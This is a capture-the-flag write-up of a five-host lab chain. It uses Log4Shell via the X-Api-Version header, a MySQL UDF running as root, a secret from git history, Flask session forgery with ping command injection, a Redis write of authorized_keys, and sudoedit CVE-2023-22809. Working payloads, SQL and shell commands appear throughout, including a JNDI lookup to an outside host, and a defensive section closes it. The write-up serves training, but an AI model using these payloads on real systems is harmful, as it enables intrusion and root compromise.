# Machine Breaker — Log4Shell to a Redis-as-root SSH write and a sudoedit wildcard

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Machine Breaker |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 1100 pts |
| **Target** | `10.3.2.167:8080` — Apache Tomcat (Novellent HR Portal) |
| **Flags** | 5 flags — `FLAG{7a3f8c1e2b9d4f6a8e5c2d1f3b7a9e4c}`<br>`FLAG{l0g4sh3ll_r0de_th3_br0adcast}`<br>`FLAG{mysqld_as_r00t_1s_a_bad_1d3a}`<br>`FLAG{git_h1st0ry_k33ps_th3_t00lkit}`<br>`FLAG{f0rg3d_th3_dec1s10n_3ngin3}` |

**Print edition:** [`pdf/machine-breaker.pdf`](../pdf/machine-breaker.pdf)


## TL;DR

A five-host chain behind Novellent Data Systems' public HR portal. The edge is a Spring-Boot/Tomcat portal that logs the `X-Api-Version` header with a vulnerable Log4j — Log4Shell gives the first shell as `webapp`. Bundled MySQL credentials plus a root mysqld and the `FILE` privilege become a UDF root shell; a stale CI key in `/var/backups` opens the DevOps Gitea box; a deleted `.env.prod` in git history yields the Flask secret key; forging an admin session turns a `ping` wrapper into command injection; and the management API's `REDIS_PW` unlocks a root-owned Redis that writes an `authorized_keys`. On the vault, a `sudoedit` wildcard rule (CVE-2023-22809) is root.

## The brief

> For months the campaign has adapted faster than Operation Cyber Muster could counter it: countermeasures land, then get retuned in real time, as if something behind the screens were watching every move. Signals intelligence has traced that adaptive core to Novellent Data Systems AB, a vendor front in The Broadcaster's Relay. Everything behind Novellent answers, eventually, to Korivo, the decision-engine layer that has been steering the attacks, the machine the taskforce chased on rumour for months before Drayburn gave it a name.
>
> Novellent's public HR portal is the one edge its handlers got careless with: it faces the open internet, and it is your way in. Under the taskforce's warrant, which covers anything The Broadcaster controls, breach that edge and walk the chain back, through Novellent's production data, their DevOps history, and Korivo's own orchestration layer, until you reach the vault where the operation's kill-key is staged.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, OS Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.3.2.167:8080` — Novellent HR Portal (Tomcat, Java 11) |
| Service | Spring Boot / Tomcat; `X-Api-Version` header logged by Log4j |
| Supplied artefacts | Docker Compose stack; only the portal faces the internet |
| Credentials | MySQL `hrapp`, Redis `REDIS_PW` (recovered mid-chain) |

Novellent is the vendor front behind Korivo, the decision engine steering the attacks. The kill-key — a 32-character secret split across two vault files — sits at the end of a chain we had to walk hop by hop.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| Edge | HR portal `10.3.2.167:8080` | only public host | Log4Shell → shell as `webapp` → flag 1 + MySQL creds |
| Production | prod-db `192.168.30.10` | reached from portal | root mysqld + `FILE` → UDF root shell → flag 2 + CI key |
| DevOps | devops-git `192.168.40.10` | reached from prod-db | stale CI key → Gitea; git history → flag 3 + Flask key |
| Orchestration | platform-api `192.168.50.10` | reached from DevOps | forged admin session → command injection → flag 4 + `REDIS_PW` |
| Vault | vault `192.168.60.10` | reached from platform-api | Redis-as-root RDB write → SSH → sudoedit CVE → flag 5 |


### Chain at a glance

```text
 [1] Edge  HR portal 10.3.2.167:8080   X-Api-Version logged via Log4j → ${jndi:ldap://…}
      │  trustURLCodebase=true → socket class → webapp shell
      ├─▶ Off Air_1  FLAG{l0g4sh3ll_r0de_th3_br0adcast}
      │  /proc/self/environ → SPRING_DATASOURCE_URL + MYSQL_PASSWORD
      ▼
 [2] Production  prod-db 192.168.30.10   hrapp has FILE; mysqld runs as root
      │  INTO DUMPFILE lib_mysqludf_sys_64.so → CREATE FUNCTION sys_exec → uid=0
      ├─▶ Off Air_2  FLAG{mysqld_as_r00t_1s_a_bad_1d3a}
      │  /var/backups/ci_backup.key
      ▼
 [3] DevOps  devops-git 192.168.40.10   Gitea 1.19.4 → deleted .env.prod still in history
      ├─▶ Off Air_3  FLAG{git_h1st0ry_k33ps_th3_t00lkit}   + FLASK_SECRET_KEY
      ▼
 [4] Orchestration  platform-api 192.168.50.10:5000   forged Flask session → role=admin
      │  ping -c 1 {host} with shell=True → 127.0.0.1;id
      ├─▶ Off Air_4  FLAG{f0rg3d_th3_dec1s10n_3ngin3}   + REDIS_PW
      ▼
 [5] Vault  vault 192.168.60.10   Redis as root → RDB authorized_keys → ssh redis
      │  sudoedit wildcard (CVE-2023-22809) → root ; manifest sets assembly order
      └─▶ Off Air_5  FLAG{7a3f8c1e2b9d4f6a8e5c2d1f3b7a9e4c}
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{l0g4sh3ll_r0de_th3_br0adcast}` | Off Air_1 | HR portal — `/home/webapp/flag1.txt` (Log4Shell) |
| `FLAG{mysqld_as_r00t_1s_a_bad_1d3a}` | Off Air_2 | prod-db — `/root/flag2.txt` (MySQL UDF) |
| `FLAG{git_h1st0ry_k33ps_th3_t00lkit}` | Off Air_3 | devops-git — `# VA_FLAG3=` in deleted `.env.prod` (commit `b121f65`) |
| `FLAG{f0rg3d_th3_dec1s10n_3ngin3}` | Off Air_4 | platform-api — `/home/webapp/flag4.txt` (forged session) |
| `FLAG{7a3f8c1e2b9d4f6a8e5c2d1f3b7a9e4c}` | Off Air_5 (crown) | vault — `/root/vault/{IRONBOUND_MANIFEST,HERONWATCH_SALT}.txt` |

## Reconnaissance

1. The local LAN `/22` (10.3.0.0/22) shadowed the VPN's 10.0.0.0/16 route, so the target appeared "down" until we pinned a host route:

```bash
ip route get 10.3.2.167          # -> dev eth0 (no such host on the LAN)
sudo ip route add 10.3.2.167/32 dev csc
curl -sI http://10.3.2.167:8080/ # 200, JSESSIONID, Tomcat error pages
curl -s http://10.3.2.167:8080/openapi.yaml
```

2. `gobuster` (common + raft-medium) found only `/login` — no hidden paths, so the flaw is in a handler we already know. Login SQLi probes (`' OR 1=1--`, `SLEEP(5)`, `pg_sleep(5)`) all returned the same `302 → /login?error` with no timing change → not injectable.

**Read:** the public API docs described `X-Api-Version` as "recorded in the application log alongside the request" — a pre-auth header reaching a logger in a Java servlet stack is Log4j's exact signature.

## The investigation

**Why Log4Shell was the edge, not the login form.** The login was hardened (uniform 302 with no timing delta), but the documented, logged, pre-auth `X-Api-Version` header was the flaw. A `tcpdump` on the tunnel while sending `${jndi:ldap://<my-ip>:1389/a}` produced two SYNs from `10.3.2.167` — proof of the JNDI lookup before any exploit server existed.

**Why the first shell was enough to find the database.** `/home/webapp/flag1.txt` was readable, but the prize was the process environment: `SPRING_DATASOURCE_URL` and `MYSQL_PASSWORD` in `/proc/self/environ`. The `CHANGELOG.md` line "Actuator dashboard endpoints re-enabled … (env/health/mappings)" told us where the *username* was; the actuator binds only on `127.0.0.1:9090`, so `/actuator/env` from the shell leaked `spring.datasource.username=hrapp`.

**Why MySQL root, not `LOAD_FILE`.** `hrapp` held `FILE` and `secure_file_priv` was empty, but `mysqld` ran as root and `/usr/lib/mysql/plugin/` was writable — a *root* primitive, not a file-read primitive. One `sys_exec('id')` returning `uid=0` also explained the flag text (`mysqld_as_r00t…`).

**Why read the deleted commit.** The commit list had the tell: `Add prod env config` (`b121f65`) immediately followed by `Remove prod env file — use deployment secrets instead`. A secret removed in a later commit is still in the earlier tree — `raw/commit/b121f65/.env.prod` returned the flag *and* the Flask key.

**Why Redis, not SSH, opened the vault.** `192.168.60.10` exposed only 22 and 6379. SSH rejected every key and password we owned. The orchestrator's environment carried `REDIS_PW`; `ACL WHOAMI/LIST` showed `user default on … ~* +@all`, and `CONFIG SET dir /root` **succeeded**, proving the Redis process is uid 0 — that is the privesc.

**Why the manifest mattered.** Two 16-hex files are trivially confusable — the brief said "assemble the two halves in order", but the *order* is not recoverable from the filenames or the contents. `deploy-manifest.json`'s `assemble_order = ["IRONBOUND_MANIFEST.txt", "HERONWATCH_SALT.txt"]` is the only thing that makes the 32-character key unambiguous. This is a small but real lesson: when a flag is split across files, the *ordering* is part of the secret, and the challenge often stores it in a separate manifest precisely so you read it rather than guess.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| SQLi probes on `/login` | uniform `302 → /login?error`, no timing change | the login is hardened; the header is the flaw |
| `LOAD_FILE` guesses on `/root/flag2.txt` | blocked on permissions | a UDF is needed, not a file-read primitive |
| SSH to the vault with the CI key + every owned password | rejected | SSH is not the vault's door |
| Redis RDB write to `/etc/cron.d` | silent — no cron daemon in the vault image | the key, not a cron job, is the reliable primitive |

### Where we got stuck

Redis's `AUTH` was the slowest single step. The first attempt failed with `-WRONGPASS invalid username-password pair` — but the password was correct. Redis 6 treats `AUTH <a> <b>` as user+pass, so pipelining `AUTH <pw>` and `PING` as three tokens made the server read `PING` as the password. Sending `AUTH <pw>` as its own RESP command returned `+OK` immediately. It cost us a wrong turn reading the recovered key as a user account rather than a server command quirk.

## The breakthrough

`CONFIG SET dir <path>` is a filesystem oracle: `+OK` proves the directory exists *and* is reachable by the Redis uid, while `No such file or directory` is a clean negative. `CONFIG SET dir /root` returning `+OK` proved Redis runs as root — turning an authenticated cache client into an arbitrary root file write.

## Exploitation

### Hop 1 — Log4Shell (flag 1)

```bash
# prove the lookup before any exploit server exists
sudo tcpdump -i csc -n "host 10.3.2.167 and not port 8080"
curl -s -o /dev/null -H 'X-Api-Version: ${jndi:ldap://100.64.26.33:1389/a}' \
     http://10.3.2.167:8080/api/v1/employees
# 10.3.2.167.42324 > 100.64.26.33.1389: Flags [S]   <- JNDI lookup confirmed
```

The app ran with `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`, so a remote class load works even on Java 11. A hand-rolled BER LDAP referral plus an HTTP-hosted class and a reverse-shell listener:

```text
CONNECTED user=webapp os=Linux java=11.0.32.1
uid=1001(webapp) gid=1001(webapp) groups=1001(webapp)
cat /home/webapp/flag1.txt   ->  FLAG{l0g4sh3ll_r0de_th3_br0adcast}
```

### Hop 2 — MySQL UDF as root (flag 2)

The portal image has a JRE but no `javac`/`unzip`, so a helper (`--release 11`) was compiled on Kali, served over HTTP, and run in-container to load the JDBC driver from the Spring Boot fat jar via `URLClassLoader`.

```sql
SHOW GRANTS FOR CURRENT_USER();   -- GRANT SELECT, INSERT, UPDATE, DELETE, FILE ON *.* TO hrapp@%
SELECT @@secure_file_priv;        -- (empty)  and mysqld runs as root
SELECT LOAD_FILE('/etc/passwd');  -- works
SELECT 'x' INTO DUMPFILE '/usr/lib/mysql/plugin/wtest.txt';  -- writable plugin dir
```

```sql
SELECT 0x7f454c46… INTO DUMPFILE '/usr/lib/mysql/plugin/lmudf.so';
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lmudf.so';
SELECT sys_exec('id > /tmp/idout 2>&1');
SELECT LOAD_FILE('/tmp/idout');   -- uid=0(root) gid=0(root)
SELECT LOAD_FILE('/root/flag2.txt');  -- FLAG{mysqld_as_r00t_1s_a_bad_1d3a}
```

The DB host is dual-homed (`192.168.30.10` / `192.168.40.20`); a reverse shell pivots onward.

### Hop 3 — DevOps git history (flag 3)

```bash
curl -s "http://192.168.40.10:3000/api/v1/repos/search?limit=50"     # korivo/platform-api (public)
curl -s "http://192.168.40.10:3000/api/v1/repos/korivo/platform-api/commits?limit=50"
curl -s "http://192.168.40.10:3000/korivo/platform-api/raw/commit/b121f65e1bb02e309c714646990fa36053bf3a00/.env.prod"
```

```text
FLASK_SECRET_KEY=***
# VA_FLAG3=FLAG{git_h1st0ry_k33ps_th3_t00lkit}
```

### Hop 4 — forged session → command injection (flag 4)

`192.168.50.10:5000` runs the Korivo platform-api (Flask 2.3.0). `/admin/diagnostics` is admin-gated but runs `subprocess.run(f"ping -c 1 {host}", shell=True)`:

```python
s = URLSafeTimedSerializer(FLASK_SECRET_KEY, salt='cookie-session',
                           serializer=TaggedJSONSerializer(),
                           signer_kwargs={'key_derivation':'hmac','digest_method':hashlib.sha1})
s.dumps({'user':'admin','role':'admin'})
```

```bash
curl -s -b "session=<forged>" \
  "http://192.168.50.10:5000/admin/diagnostics?host=127.0.0.1%3Bid"
{"returncode":0,"stdout":"uid=1000(webapp) gid=1000(webapp) …\n"}
```

The injection inherits the Flask environment, so `env` exposed `ADMIN_PASSWORD`, `FLASK_SECRET_KEY` and `REDIS_PW`.

```text
cat /home/webapp/flag4.txt  ->  FLAG{f0rg3d_th3_dec1s10n_3ngin3}
```

### Hop 5 — Vault (flag 5)

```python
# Redis 6.0.16 - send AUTH as its own command
AUTH <REDIS_PW>        -> +OK
CONFIG SET dir /root   -> +OK        # proves uid 0
CONFIG SET dir /home/redis/.ssh     -> +OK   (exists)
CONFIG SET dbfilename authorized_keys
SET k "\n\nssh-ed25519 AAAA… davey\n\n"
SAVE                               # RDB containing our key, written as root
```

```bash
ssh -i vaultkey redis@192.168.60.10   # uid=101(redis)
sudo -n -l
# (root) NOPASSWD: sudoedit /var/log/redis/*.log
```

sudo 1.9.9 blocks plain sudoedit on a writable directory, so:

```bash
chmod 550 /var/log/redis                      # we own the dir; removes the "writable directory" refusal
EDITOR="/tmp/ed.sh -- /etc/sudoers" sudo -n -e /var/log/redis/redis-server.log   # CVE-2023-22809
sudo -n -l                                    # (ALL) NOPASSWD: ALL
```

`/tmp/ed.sh` appends `redis ALL=(ALL) NOPASSWD: ALL` to every file sudoedit hands it.

```text
/root/vault/deploy-manifest.json : { "assemble_order": ["IRONBOUND_MANIFEST.txt", "HERONWATCH_SALT.txt"] }
/root/vault/IRONBOUND_MANIFEST.txt : 7a3f8c1e2b9d4f6a
/root/vault/HERONWATCH_SALT.txt    : 8e5c2d1f3b7a9e4c
```

**Kill-key:** `7a3f8c1e2b9d4f6a8e5c2d1f3b7a9e4c` → `FLAG{7a3f8c1e2b9d4f6a8e5c2d1f3b7a9e4c}`

## Capturing the flag

```text
$ cat /root/vault/IRONBOUND_MANIFEST.txt /root/vault/HERONWATCH_SALT.txt
7a3f8c1e2b9d4f6a8e5c2d1f3b7a9e4c
```

Validation: the deploy manifest's `assemble_order` names the two files in sequence, and the brief states "assemble the two halves in order" — the two 16-hex halves are trivially confusable without that ordering, and concatenated they form the 32-character kill-key.

## How we solved it — reasoning

The brief named the chain before any packet was sent — *portal → production data → DevOps history → orchestration layer → vault* — turning recon into a checklist of expected hand-offs rather than blind scanning, and every finding was tested against "is this the thing that unlocks the **next** host?". The through-line was that each host's own files carried the next credential: process `environ`, a `/var/backups` README, a deleted git commit, and the orchestrator's `REDIS_PW`.

Four deductions mattered most. First, the edge was the *header*, not the login form: a documented, pre-auth `X-Api-Version` that "is recorded in the application log" is Log4j's exact signature, and a `tcpdump` SYNs callback proved the JNDI lookup before any exploit server existed. Second, a writable plugin dir under a *root* mysqld is a root primitive, not a file-read primitive — so a UDF, not `LOAD_FILE`, was the right escalation. Third, a secret removed in a later commit still lives in the earlier tree, so the "Remove prod env file" commit's parent was the real target. Fourth, `CONFIG SET dir /root` returning `+OK` proved Redis ran as uid 0, which turned an authenticated cache client into arbitrary root file write — and the discarded alternative (SSH to the vault) had already been ruled out by a full port scan and rejected keys.

## Traps and gotchas

- **The access IP looked "down" because of a local route**, not the lab — a `/32 via csc` fixed it; nmap with `-Pn` still reported "0 hosts up" until then.
- **Spring Boot fat jars hide their JDBC driver** — extract it and use a `URLClassLoader`; `-cp app.jar` cannot see `BOOT-INF/lib/*.jar`.
- **UDF output is binary-hostile** — write command output to a file and read it back with `LOAD_FILE`.
- **Redis 6 `AUTH` takes two arguments** — send `AUTH <pw>` as its own RESP command, never pipelined with the next command.
- **The RDB cron drop is silent** — the vault image runs `redis-server` + `sshd` only, so an `authorized_keys` write is the reliable primitive.
- **The kill-key halves are trivially confusable** — `deploy-manifest.json`'s `assemble_order` is the only thing that makes the 32-character key unambiguous; always read the manifest before concatenating.
- **`tcpdump` the tunnel to confirm the JNDI callback before building any exploit server** — two SYNs from the target to our listener proved the header reached Log4j, saving a full exploit build on a guess.
- **The prod-db host is dual-homed** (`192.168.30.10` / `192.168.40.20`) — a reverse shell from it reaches the DevOps subnet directly, which is the pivot.

## Defending against this

- **Upgrade Log4j and never launch a JVM with `trustURLCodebase=true`.** Add a JNDI lookup allow-list and disable remote class loading; the remote class load only worked because the flag explicitly re-enabled it on Java 11.
- **Never run `mysqld` as root, and drop the `FILE` privilege from application roles.** Set `secure_file_priv` to a non-writable path — the UDF path required a root mysqld *and* a writable plugin directory to become a root primitive.
- **Treat committed secrets as compromised.** Anything that ever entered version control must be rotated; the "Remove prod env file" commit did not remove the secret, it only removed the file from the latest tree.
- **Use `shell=False` with argument arrays instead of string interpolation** in `subprocess` calls — `ping -c 1 {host}` with `shell=True` is command injection the moment `host` is attacker-controlled.
- **Bind Redis to loopback with a strong `requirepass`, and run it as a non-root user** so `CONFIG SET dir` cannot write system paths; an authenticated cache client should never double as a root file writer.

## Appendix — hop summary

```text
Log4Shell (X-Api-Version header) -> webapp shell -> flag 1
MySQL FILE + writable plugin dir -> lib_mysqludf_sys -> uid 0 -> flag 2
/var/backups/ci_backup.key -> Gitea -> deleted .env.prod -> flag 3 + Flask key
Forged Flask session -> /admin/diagnostics cmd injection -> flag 4 + REDIS_PW
Redis root RDB write -> authorized_keys -> sudoedit CVE-2023-22809 -> kill-key
```

## Tags

`log4shell`, `jndi`, `ldap-referral`, `spring-boot`, `actuator`, `mysql`, `udf`, `lib_mysqludf_sys`, `privesc`, `gitea`, `git-history`, `flask`, `session-forgery`, `command-injection`, `redis`, `rdb-file-write`, `ssh`, `sudoedit`, `cve-2023-22809`, `multi-tier-pivot`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.3.2.167), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
